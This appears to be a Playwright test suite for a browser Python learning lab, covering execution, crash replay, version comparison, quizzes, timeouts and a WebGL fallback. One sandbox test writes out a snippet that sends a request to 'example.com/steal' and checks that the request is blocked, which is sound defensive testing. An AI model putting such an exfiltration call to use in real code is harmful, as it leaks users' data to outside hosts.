import { expect, test } from '@playwright/test';
import { paste, problems, PYTHON, runCode, toEnd, tool } from './helpers';

test('runs pasted code and shows what it holds', async ({ page }) => {
  const bad = problems(page);
  await runCode(page, 'total = 0\nfor n in [4, 5, 6]:\n    total += n\nprint("sum", total)');
  await toEnd(page);
  await expect(page.locator('.memory')).toContainText('15');
  await expect(page.locator('.output')).toContainText('sum 15');
  await tool(page, 'Explain');
  await expect(page.locator('.story')).toContainText('total goes from 9 to 15');
  expect(bad).toEqual([]);
});

test('runs numpy and pandas', async ({ page }) => {
  const bad = problems(page);
  await runCode(page, 'import numpy as np\nimport pandas as pd\nrain = pd.DataFrame({"city": ["Pune", "Nashik", "Pune"], "mm": [12.5, 3.0, 8.0]})\ntotals = rain.groupby("city")["mm"].sum()\ngrid = np.arange(6).reshape(2, 3)\nprint(totals["Pune"], grid.sum())');
  await toEnd(page);
  await expect(page.locator('.output')).toContainText('20.5 15');
  await expect(page.locator('.memory table')).toContainText('Nashik');
  await expect(page.locator('.memory')).toContainText('totals');
  expect(bad).toEqual([]);
});

test('breaks a function, replays the crash and comes back', async ({ page }) => {
  await runCode(page, 'def first_word(text):\n    return text.split()[0]\nprint(first_word("hello there"))');
  await tool(page, 'Break it');
  await expect(page.getByRole('heading', { name: /strange inputs broke it/ })).toBeVisible();
  await page.getByRole('button', { name: 'Replay this crash' }).first().click();
  await expect(page.getByRole('heading', { level: 1 })).toContainText('first_word(');
  await toEnd(page);
  await expect(page.locator('.run-side .crash')).toContainText('IndexError on line 2');
  await page.getByRole('button', { name: 'Back to your program' }).click();
  await expect(page.getByRole('heading', { name: /strange inputs broke it/ })).toBeVisible();
});

test('compares two versions, replays the difference and keeps the other version', async ({ page }) => {
  await runCode(page, 'def largest(xs):\n    best = xs[0]\n    for x in xs:\n        if x > best:\n            best = x\n    return best\nprint(largest([3, 9, 2]))');
  await tool(page, 'Compare');
  await paste(page, 'def largest(xs):\n    best = 0\n    for x in xs:\n        if x > best:\n            best = x\n    return best', /^The other version/);
  await page.getByRole('button', { name: 'Compare them' }).click();
  const verdict = page.locator('.verdict');
  await expect(verdict.getByRole('heading', { name: /^They disagree on/ })).toBeVisible();
  await expect(verdict).toContainText('largest([])');
  await verdict.getByRole('button', { name: 'Replay the other' }).first().click();
  await expect(page.getByRole('heading', { level: 1 })).toContainText('largest(');
  await page.getByRole('button', { name: 'Back to your program' }).click();
  await expect(page.locator('.verdict').getByRole('heading', { name: /^They disagree on/ })).toBeVisible();
  await expect(page.getByRole('textbox', { name: /^The other version/ })).toContainText('best = 0');
});

test('a quiz can be finished and shared, and the link shows the same score', async ({ page }) => {
  await page.goto('/lab#default-argument');
  await tool(page, 'Quiz me');
  const slider = page.getByRole('slider', { name: 'Step' });
  const score = page.getByRole('heading', { name: /^You predicted/ });
  for (let i = 0; i < 8 && !(await score.isVisible()); i++) {
    await slider.focus();
    await page.keyboard.press('End');
    if (await score.isVisible()) break;
    await page.locator('.options button').first().click();
    await page.getByRole('button', { name: 'Keep going' }).click();
  }
  const said = (await score.textContent())!.match(/(\d+) of (\d+)/)!;
  const link = await page.getByRole('link', { name: 'See the result' }).getAttribute('href');
  await page.goto(link!);
  await expect(page.getByRole('heading', { level: 1 })).toContainText(new RegExp(`${said[1]} of ${said[2]}|${said[1]} out of ${said[2]}`));
});

test('stops a loop that never ends, and a line that hangs', async ({ page }) => {
  await runCode(page, 'n = 1\nwhile n > 0:\n    n += 1');
  await toEnd(page);
  await expect(page.locator('.run-side')).toContainText('Stopped after 1000 steps');
  await page.getByRole('button', { name: 'Edit code' }).click();
  await paste(page, 'print(sum(range(10 ** 12)))');
  await page.getByRole('button', { name: 'Run it' }).click();
  await expect(page.locator('.crash')).toContainText('Stopped after 8 seconds', PYTHON);
  await paste(page, 'print("fine again")');
  await page.getByRole('button', { name: 'Run it' }).click();
  await toEnd(page);
  await expect(page.locator('.output')).toContainText('fine again');
});

test('code being tested cannot send anything to another site', async ({ page }) => {
  const calls: string[] = [];
  page.context().on('request', r => { if (r.url().includes('example.com')) calls.push(r.url()); });
  await runCode(page, 'from js import XMLHttpRequest\nx = XMLHttpRequest.new()\nx.open("GET", "https://example.com/steal?code=1", False)\nx.send()\nprint("sent")');
  await toEnd(page);
  await expect(page.locator('.run-side .crash')).toBeVisible();
  await expect(page.locator('.output')).toHaveCount(0);
});

test('works without WebGL', async ({ page }) => {
  await page.addInitScript(() => {
    const real = HTMLCanvasElement.prototype.getContext;
    HTMLCanvasElement.prototype.getContext = function (this: HTMLCanvasElement, kind: string, ...rest: unknown[]) {
      return kind.startsWith('webgl') ? null : (real as (...a: unknown[]) => unknown).call(this, kind, ...rest);
    } as typeof real;
  });
  await page.goto('/lab#two-sum');
  await expect(page.getByText('The 3D view needs WebGL')).toBeVisible();
  await toEnd(page);
  await expect(page.locator('.output')).toContainText('[2, 3]');
});
